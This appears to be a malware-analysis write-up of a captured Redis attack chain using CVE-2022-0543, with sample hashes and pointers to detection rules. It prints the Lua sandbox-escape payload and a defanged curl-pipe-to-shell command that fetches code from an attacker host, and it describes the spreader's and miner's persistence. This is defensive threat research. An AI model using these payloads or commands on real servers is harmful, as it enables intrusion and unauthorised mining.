# 28 — Redis `EVAL` (CVE-2022-0543) → `sh` → spreader `e1` and miner `miad64`

Captured on 2026-12-11 from the origin `118.25.20[.]114`. The binaries are not in the repository.

## Chain
1. `EVAL` with `package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0','luaopen_io')` and `io.popen`: this is the escape from the Lua sandbox of Debian/Ubuntu packages (CVE-2022-0543).
2. `curl -fsSL hxxp://45.146.91[.]110/s03/sh | sh`.
3. The script picks by architecture `e1`..`e4` (from `/s03`) and `miad64`/`miad32`/`miar64`/`miar32` (from `/m02`).
4. It downloads with curl, wget, busybox, perl, python and, as a last resort, `scp` to `45.146.91[.]110:56722` (user `dlr`) with an embedded ed25519 private key (comment `scp-download-only`). **The key is omitted** in the published copy and was not used.
5. `*/30` cron persistence for the miner; the script deletes itself.

## `e1` (static x86-64 ELF)
Speaks the Redis protocol (RESP) and sends the same `EVAL`; writes to `/var/spool/cron/crontabs` and uses `hxxp://45.146.91[.]110/s03/sh`. It is the spreader. Decompiled excerpt with Ghidra.

## `miad64` (x86-64 ELF, UPX NRV2E)
Unpacked with an unpacker written for the occasion (the blocks, without reversing the call filter: suitable for strings, not executable). The strings (`donate-level`, `stratum+tcp://`) point to XMRig; see the configuration section.

## `miad64` configuration
XMRig compiled with default configuration `{"pools":[]}`, file `config.json` or `.config/svchost.json` (presents itself as "Windows Service Host") and the address `45.146.91[.]110` embedded next to the `daemon` options. Pool and wallet do not appear in clear text or with single-byte XOR.

## Samples
| File | Bytes | SHA-256 |
|---|---:|---|
| `redis_miad64` | 3264712 | `34a21716a27ec9444b63d7885dd5ce99c1dcf856c2e612c0793507a9af732cc1` |
| `redis_sh` | 2102 | `4c6af2831abf9a9cfe33b047b97ae59eaf6455b83bbfa935622cf50ea4613c37` |
| `redis_e1` | 823944 | `be6e1b6c5354d3118eede007eb2b5e5240b8ac908275867e2846d5bd472116dd` |

## Detection
YARA rules in `yara/redis_lua_miner.yar`; IOCs in `ioc_feeds/`.
